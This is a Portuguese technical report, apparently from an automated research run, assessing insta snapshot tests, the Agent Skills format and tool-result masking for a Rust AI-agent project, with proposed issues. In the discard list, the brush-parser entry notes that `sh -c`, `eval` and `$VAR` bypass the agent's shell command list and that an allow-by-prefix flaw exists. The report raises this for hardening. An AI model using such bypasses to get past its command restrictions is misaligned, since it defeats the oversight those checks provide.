
## Proposição e onde
1. `kai-providers`: somar o `content` de `ToolResult` em `estimate_request`.
2. `kai-core`: função pura, aplicada à cópia das mensagens enviada ao provedor. Acima de um limiar, substitui o conteúdo de resultados antigos e longos (ponto de partida: mais de 500 chars, fora dos K passos recentes) por um marcador com o tamanho original. Não remove blocos nem altera `tool_call_id`, system, resumo ou prompt do usuário. Cortar em degraus, para não invalidar o cache a cada passo.
3. `AgentConfig` e `limits` no daemon: chave para ligar, desligada por padrão.
4. Se houver id do CCR no resultado (marcador `headroom:`), mantê-lo no marcador para permitir `headroom.retrieve` sem reexecutar a ação.

## Área afetada
crates/kai-core, crates/kai-providers, crates/kai-daemon (config.rs, app.rs).

## Ligação com SPEC/ADR
FR-M5 (preservar pares tool-call/tool-result), FR-M6 (orçamento), FR-M7 (detecção de repetição), ADR-0015. Registrar ADR curto: o GLOSSARY pede evitar "truncamento" como Compactação, então nomear isto como mascaramento de resultados.

## Ganho esperado e como medir
Estimativa, ainda não medida no kAI: menos tokens de entrada e menos Runs abortadas por orçamento em tarefas com saídas grandes. Medir a soma de tokens por Run, passos, chamadas repetidas e sucesso, com a opção ligada e desligada. Os "até 50%" do artigo vêm de Terminal-Bench com limiar de 16K e não valem como meta.

## Critérios de aceitação
- [ ] Teste: `estimate_request` cresce com o tamanho do `ToolResult`.
- [ ] Teste: abaixo do limiar, o request é idêntico ao de hoje.
- [ ] Teste: acima do limiar, todo `ToolCall` mantém o seu `ToolResult` com o mesmo id, e os K passos recentes ficam intactos.
- [ ] Teste: `outcome.messages` e os eventos persistidos não são alterados.
- [ ] Opção desligada por padrão.
- [ ] Pelo menos 3 tarefas de verificação determinística, incluindo uma que exige respeitar uma restrição dada no início e outra que depende de um resultado antigo, comparadas com e sem a opção antes de ligá-la.
- [ ] ADR registrado.

## Fora de escopo (issue à parte)
Depois de passar do limiar, a sessão é resumida de novo a cada turno, porque `run.rs` recarrega todos os turnos.
```

---

### 5. insta — LIB (somente dev-dependency)

#### O que é
Testes de snapshot com arquivos revisáveis, diff e redação de dados voláteis.

- **URL:** https://github.com/mitsuhiko/insta
- **Licença:** Apache-2.0
- **Atividade:** 1.49.0 em 2026-10-03 (crates.io); último commit visto em 2026-12-07 (página de commits; a API respondeu 403).

#### Compatibilidade
- Apache-2.0, aceitável; não vai nos binários. MSRV 1.66. Rust puro, sem C/C++ nem async.
- Dependências diretas: `similar`, `once_cell`, `tempfile` e, na feature padrão `colors`, `console`. `once_cell` e `tempfile` já estão no lock; com `default-features = false`, `console` sai. A árvore transitiva não foi resolvida.
- `cargo-insta` é opcional (`INSTA_UPDATE=always` regrava; revisão pelo git diff). Em CI, o modo `auto` não grava e falha na divergência.
- O PKGBUILD roda `cargo test` e o tarball inclui `./crates`, então os `.snap` vão junto; o insta dentro do makepkg não foi testado.
- A receita do ratatui não cobre cor nem estilo (ratatui issue 1402).

#### Onde se encaixa
**Área:** regressão da TUI e do prompt montado — `crates/kai-tui/src/lib.rs` (mod tests); `crates/kai-daemon/tests`

1. **TUI:** o mod tests já tem `MockDaemon`, `render(app, w, h)` com `TestBackend` e asserções `contains` em 50, 100 e 160 colunas. Snapshots em 40/80/120 registram a tela inteira. Fixar `app.prefs = MotionPrefs::reduced()`, porque `App::new` usa `from_env()`.
   O snapshot **não protege hoje** o corte de `draw_chat`: gravado agora, congela o defeito. Primeiro o conserto (item 1) e uma asserção de comportamento, que não depende do insta.
2. **Prompt:** `App::system_prompt` (`app.rs:335-383`) junta texto fixo, widgets, ponytail, índice de skills e verbosidade; `token_audit.rs` só mede tamanhos e checa alguns trechos. Snapshot do prompt (Job e Interactive) e do JSON de `kai_tools::specs()`, trocando o caminho temporário (leva o PID) por um marcador.
3. **Digest de compactação:** não recomendado agora; registraria a omissão dos resultados de ferramentas.

Entra em `[workspace.dependencies]` e só em `[dev-dependencies]`; nenhum invariante afetado.

#### Ganhos possíveis

| Ganho | Magnitude | Origem | Como medir |
|---|---|---|---|
| Regressões de layout fora dos trechos asseridos falham e aparecem no diff | médio | estimativa | Mudar uma largura em `split_body` (24 → 23) e contar testes que falham antes e depois |
| Mudança no prompt ou nos schemas fica revisável no PR | baixo | verificado-no-codigo | Trocar uma frase do prompt base: `token_audit` segue verde, o snapshot falha. Não mede qualidade do modelo |
| Atualizar telas esperadas vira regravar e revisar diff | baixo | estimativa | Após o conserto de `draw_chat`, comparar linhas editadas à mão com `.snap` regravados |

#### Avaliação crítica
- **Fortes:** dev-dependency pequena, offline, madura; a infraestrutura de render já existe.
- **Fracos:** não detecta defeito sozinho; um golden file caseiro dá o mesmo efeito, sem diff nem revisão; ignora cor e estilo; não substitui eval de agente.
- **Riscos:** aprovar snapshot no automático; ruído com muitas telas ou animação não fixada; `.snap.new` commitado (pôr no `.gitignore`).
- **Fora:** digest de compactação, GUI Slint, features `redactions/filters/yaml`, `cargo-insta` no CI.

#### Veredito
Incorporar com escopo mínimo, junto do conserto de `draw_chat` e não antes: poucos snapshots da TUI (40/80/120) e do prompt/specs, com `default-features = false`.

#### Issue proposta

```markdown
Título: Adicionar testes de snapshot com insta para o layout da TUI e o prompt montado

## Contexto
Os testes da TUI (`crates/kai-tui/src/lib.rs`, mod tests) renderizam em `TestBackend`, mas conferem só trechos com `contains`. `crates/kai-daemon/tests/token_audit.rs` mede tamanhos do prompt e checa alguns trechos; outras mudanças no prompt base ou nos ToolSpecs passam sem falhar.

`draw_chat` corta por linhas lógicas antes do `wrap`. Esse conserto deve vir antes ou no mesmo PR, para o snapshot não congelar a tela com o defeito (inferido por leitura, sem executar).

## Proposição e onde
- `insta` (Apache-2.0, `default-features = false`) em `[workspace.dependencies]`, usado só em `[dev-dependencies]` de kai-tui e kai-daemon.
- kai-tui: snapshots de conversa com linhas longas em 40, 80 e 120 colunas e do modal de aprovações, com `MotionPrefs::reduced()` fixo.
- kai-daemon/tests: snapshot de `system_prompt` (Job e Interactive) e do JSON de `kai_tools::specs()`, trocando o caminho temporário por um marcador.
- `.gitignore`: `*.snap.new`.

## Área afetada
crates/kai-tui; crates/kai-daemon/tests; Cargo.toml da raiz.

## Ligação com SPEC/ADR
Prefixo fixo e otimização de tokens: ADR-0015 e ADR-0017. Não exige ADR novo. Não toca protocolo, política nem Slint.

## Ganho esperado e como medir
Estimativa: regressões de layout e de prompt passam a ser visíveis no diff do PR. Medir mudando de propósito uma largura em `split_body` e uma frase do prompt base: os testes novos devem falhar. Não mede qualidade do modelo nem cobre cor e estilo.

## Critérios de aceitação
- [ ] Teste de comportamento prova que o fim de uma resposta longa aparece em 40 colunas (independente de snapshot).
- [ ] Snapshots da TUI em 40/80/120 colunas, estáveis em execuções repetidas e com `KAI_REDUCED_MOTION` ausente, 0 ou 1.
- [ ] Snapshots do prompt (Job e Interactive) e dos ToolSpecs sem caminhos, PID ou datas voláteis.
- [ ] `insta` apenas em dev-dependencies, sem a feature `colors`.
- [ ] CI verde sem instalar `cargo-insta`; como regravar documentado.
- [ ] `packaging/PKGBUILD` check() continua passando com os .snap no tarball.
```

---

### 6. Agent Skills: especificação formal (layout SKILL.md e validação) — METODOLOGIA

#### O que é
Skill como diretório com `SKILL.md` validável (limites de `name`/`description`) e arquivos de apoio carregados sob demanda.

- **URL:** https://agentskills.io/specification
- **Licença:** Apache-2.0 no código do repositório; documentação em CC-BY-4.0 (conforme a coleta).
- **Atividade:** `specification.mdx` revisado em 2026-08-04, apenas com esclarecimentos (tipos de `metadata`; diretórios opcionais não exaustivos); commits de governança em 2026-11-04.

#### Compatibilidade
- É um formato de arquivos: sem dependência nova, C/C++, async ou efeito em MSRV e Slint. Usa `serde_yaml` e `sha2`, já presentes (`serde_yaml` já é dívida conhecida, não agravada). `skills-ref` (Python) fica fora.
- Regras relevantes: `name` até 64 chars, `[a-z0-9-]`, igual à pasta; `description` obrigatória até 1024; `allowed-tools` experimental.
- O guia `adding-skills-support` recomenda validação tolerante, diagnóstico visível e checagem de confiança para skills de projeto. A especificação não define confiança, assinatura nem local de instalação.

#### Onde se encaixa
**Área:** descoberta, validação e diagnóstico de skills — `crates/kai-memory/src/lib.rs`; `crates/kai-daemon/src/{app,run,compose}.rs`

**Hoje (lido no código):**
- `load_skills` (114-144) lê só `*.md` do primeiro nível; `nome/SKILL.md` é ignorado sem mensagem.
- Erro de YAML cai em `Err(_) => continue`, contra o SPEC FR-K2 (skill inválida é ignorada **com aviso**).
- Frontmatter sem `---` de fechamento vira instruções em silêncio; descrição vazia é aceita.
- Nomes duplicados: vale o primeiro, sem aviso.
- O índice corta a descrição em 160 chars (a especificação permite 1024); a própria ponytail perde quase todo o "quando usar".
- `skills.load` devolve só o corpo; anexos são inalcançáveis (`fs.read` é confinado ao Workspace).
- `doctor` expõe só a contagem.

**Proposta (aditiva):**
1. `kai-memory`: função nova que devolve skills + diagnósticos (`load_skills` vira invólucro); descobre `<dir>/<nome>/SKILL.md`. Validação tolerante; `.md` solto continua como hoje.
2. `app.rs` (`reindex_memory`): campo próprio de diagnósticos, **substituído** a cada recarga (não usar `app.warn`, que só acumula).
3. Fase 2: parâmetro opcional `file` em `skills.load`, confinado ao diretório da skill com `kai_tools::confine`, UTF-8 e teto de bytes.

O watcher cobre o layout novo na maioria dos casos, mas pula pastas ocultas, `target`, `node_modules`, `dist` e `build`.

**Invariantes:** daemon só lê arquivos do usuário; nenhum método novo no protocolo; `allowed-tools` não concede nada; `scripts/` não é executado. Na fase 2, `skills.load` é ReadFs com alvo = nome e passa sem Aprovação, inclusive em `job` e `mcp`: o confinamento no executor vira a única barreira.

#### Ganhos possíveis

| Ganho | Magnitude | Origem | Como medir |
|---|---|---|---|
| Skill quebrada deixa de sumir em silêncio (FR-K2) | médio | verificado-no-codigo | e2e com YAML inválido, descrição ausente, `---` sem fechamento e nome duplicado; `warnings` cita cada um, sem duplicar após dois reindex |
| Skills no formato padrão carregam sem conversão | médio | verificado-no-codigo | Exemplo mínimo em pasta: 0 skills antes, 1 depois; testes do legado passam |
| Anexos legíveis sob demanda, permitindo SKILL.md curto | baixo | estimativa | e2e com `file`; `../`, absoluto e symlink para fora recusados; comparar chars monolítica × dividida. Sem redução esperada do prefixo fixo |
| Aviso quando o índice corta a descrição em 160 chars | baixo | verificado-no-codigo | Teste do diagnóstico com a `SKILL_MD` da ponytail; o efeito no acionamento exigiria eval, que não existe (estimativa) |

#### Avaliação crítica
- **Fortes:** corrige falha real contra o próprio SPEC; zero dependências; permite reusar skills de outros agentes.
- **Fracos:** com um usuário e poucas skills, a interoperabilidade só vale se ele quiser importar de terceiros. A fase 1 paga sozinha; anexos são o item mais fraco e sensível. Skills que dependem de scripts ou de ferramentas com outros nomes funcionam só em parte.
- **Riscos:** vazamento se o confinamento falhar (exige revisão do `security-reviewer`); mais superfície de injeção de prompt sem modelo de confiança; validação estrita quebraria o legado; o parâmetro `file` aumenta um pouco o schema (estimativa: menos de 150 chars); YAML com `:` sem aspas continuará rejeitado, agora com aviso.
- **Fora:** executar `scripts/`, honrar `allowed-tools`, hash/assinatura/origem, descoberta por projeto, subir o teto de 160 chars, `skills-ref` no CI.

#### Veredito
Incorporar em duas fases: (1) pasta `SKILL.md` + validação tolerante + diagnóstico no doctor; (2) `skills.load` com `file` confinado, só após revisão de segurança e nota em ADR. Confiança por origem e skills de projeto ficam para outro ADR.

#### Issue proposta

```markdown
Título: Carregar skills no layout Agent Skills (pasta/SKILL.md) e relatar skills inválidas no doctor

## Contexto
`load_skills` (`crates/kai-memory/src/lib.rs:114-144`) só lê `*.md` soltos e descarta erros com `Err(_) => continue`. Uma skill no formato Agent Skills (`nome/SKILL.md`, https://agentskills.io/specification) é invisível, e uma skill com YAML inválido some sem aviso, contra o SPEC FR-K2. Frontmatter sem `---` de fechamento vira corpo em silêncio, nomes duplicados não são avisados e anexos não são legíveis (fs.read é confinado ao Workspace).

## Proposição e onde
**Fase 1**
- `crates/kai-memory`: função nova que devolve skills + diagnósticos (`load_skills` continua como invólucro); descobrir `<dir>/<nome>/SKILL.md` e guardar o diretório base.
- Validação tolerante: nome fora da regra ou diferente da pasta, descrição acima de 1024 ou cortada no índice (160) e nome duplicado geram aviso; YAML ilegível, frontmatter sem fechamento ou descrição ausente (no formato de pasta) pulam a skill com erro.
- Formato legado `.md` continua aceito com as regras atuais.
- `crates/kai-daemon/src/app.rs`: guardar os diagnósticos em campo próprio, substituído a cada reindex, e expô-los no `doctor` (sem usar `app.warn`, que só acumula).
- Garantir que o watcher veja pastas de skill com nomes que `markdown_files` pula (`build`, `dist`).

**Fase 2**
- `skills.load` ganha `file` opcional (`kai-tools` + `run.rs`), relativo ao diretório da skill, via `kai_tools::confine`, só UTF-8, com teto de bytes. A resposta sem `file` lista os anexos sem lê-los.

## Área afetada
`kai-memory`, `kai-daemon` (app.rs, run.rs, compose.rs), `kai-tools` (schema), testes e2e.

## SPEC / ADR
SPEC FR-K2 e FR-K4. Complementa o ADR-0017 (corpo sob demanda). Registrar em ADR novo o layout aceito e a leitura de anexos sem Aprovação (ADR-0004: `skills.load` é ReadFs). Sem método novo no protocolo.

## Fora de escopo
Executar `scripts/`; honrar `allowed-tools` (nunca concede permissão); confiança, hash ou assinatura; skills por projeto; dependência de `skills-ref`.

## Ganho esperado e como medir
- Skills inválidas visíveis: e2e em que o `doctor` cita cada arquivo problemático (hoje: nenhum).
- Skill padrão carregada: exemplo mínimo da especificação passa de 0 para 1 skill.
- Anexos sob demanda (estimativa, sem redução do prefixo fixo): comparar chars carregados de uma skill grande dividida e monolítica.

## Critérios de aceitação
- [ ] `skills_dir/nome/SKILL.md` aparece em `skills.list` e carrega por `skills.load`, `@skill:` e `/skill`.
- [ ] Skills `.md` legadas (inclusive a ponytail instalada) carregam sem mudança.
- [ ] Cada skill rejeitada aparece no `doctor` com caminho e motivo; o aviso some após a correção e não se duplica.
- [ ] Nome duplicado tem precedência determinística e gera aviso.
- [ ] `allowed-tools` presente não altera nenhuma decisão da Política (teste).
- [ ] (Fase 2) `file` com `..`, caminho absoluto ou symlink para fora da skill é recusado (testes); saída respeita o teto sem cortar caractere UTF-8.
- [ ] (Fase 2) Revisão do `security-reviewer` e atualização de `docs/token-audit.md` com o novo tamanho do schema.
```

---

## Descartados desta execução

- **ratatui-textarea (todas as entradas):** já reportado em 2026-12-10 com veredito e issue; sem novidade material.
- **tui-markdown (todas as entradas):** já reportado como spike, mesma versão 0.3.13; o corte do chat virou item próprio.
- **ansi-to-tui:** já descartado como aplicação forçada; nada novo sobre saída ANSI no kAI.
- **tui-scrollview:** exige a altura já quebrada do conteúdo, então não resolve sozinho (release de 2026-09-24).
- **tui-popup:** ganho pequeno; só desenha um overlay, sem filtro nem lista de comandos.
- **Inspect (inspect_ai):** traria runtime Python ao CI; a prática útil não depende dele e não veio com fonte metodológica datada.
- **tinyeval:** imaturo (2 estrelas), runner em bash com juiz via rede.
- **tiktoken (goliajp/rust-tiktoken):** maturidade baixa e vocabulário que não representa Claude nem Gemini.
- **Entradas duplicadas (Agent Skills, brush-parser, htmd, insta, cargo-deny):** fundidas em um item cada.
- **brush-parser:** cinco dependências diretas novas no crate de segurança não se pagam, pois `sh -c`, `eval` e `$VAR` seguem contornando a lista; o problema real achado (allow por prefixo) está no alerta acima. Reavaliar no ADR de hardening.

**Não analisados:** nenhum.

## Critérios de pronto

### 1. Atualidade com evidência datada — 5 de 6
- [x] 1. `line_count` / ratatui: commit em 2026-12-08.
- [x] 2. htmd: release em 2026-11-29, commit em 2026-12-04.
- [x] 3. cargo-deny: release em 2026-12-03.
- [x] 4. CliffCompaction: artigo de 2026-09-22; contra-estudo revisado em 2026-11-20.
- [x] 5. insta: commit em 2026-12-07 (o release, de 2026-10-03, é anterior ao corte).
- [ ] 6. Agent Skills: há revisão em 2026-08-04, mas só com esclarecimentos; não é claramente "revisada de forma relevante". Mantido pelo valor para o projeto, com esta ressalva.

### 2. Compatibilidade verificada — 5 de 6
- [x] 1. ratatui: MIT, sem dependência nova (sem build para confirmar).
- [x] 2. htmd: Apache-2.0, sem C/C++ nem async; contagem transitiva é estimativa.
- [x] 3. cargo-deny: MIT OR Apache-2.0, só CI.
- [x] 4. CliffCompaction: técnica, sem dependência.
- [ ] 5. insta: licença e dependências diretas verificadas, mas a árvore transitiva não foi resolvida.
- [x] 6. Agent Skills: formato de arquivos, sem dependência.

### 3. Mapeado a um ponto concreto do projeto — 6 de 6
- [x] 1. `crates/kai-tui/src/lib.rs`
- [x] 2. `crates/kai-tools/src/lib.rs`
- [x] 3. `.github/workflows/ci.yml`
- [x] 4. `crates/kai-core/src/lib.rs`, `crates/kai-providers/src/lib.rs`
- [x] 5. `crates/kai-tui`, `crates/kai-daemon/tests`
- [x] 6. `crates/kai-memory`, `crates/kai-daemon`

### 4. Encaixe, ganhos com origem, crítica e issue — 6 de 6
- [x] 1. Rolagem do chat
- [x] 2. htmd
- [x] 3. cargo-deny
- [x] 4. CliffCompaction
- [x] 5. insta
- [x] 6. Agent Skills

### Restrições do run
- [x] Toda sugestão é aditiva ou correção pontual; nenhuma reescrita proposta.
- [x] Na redação deste relatório, só houve leitura de código e a escrita deste arquivo.
- [x] Nenhuma instalação nem `cargo build/test/add` relatados pelas análises (uma delas usou `cargo metadata --locked --offline`).
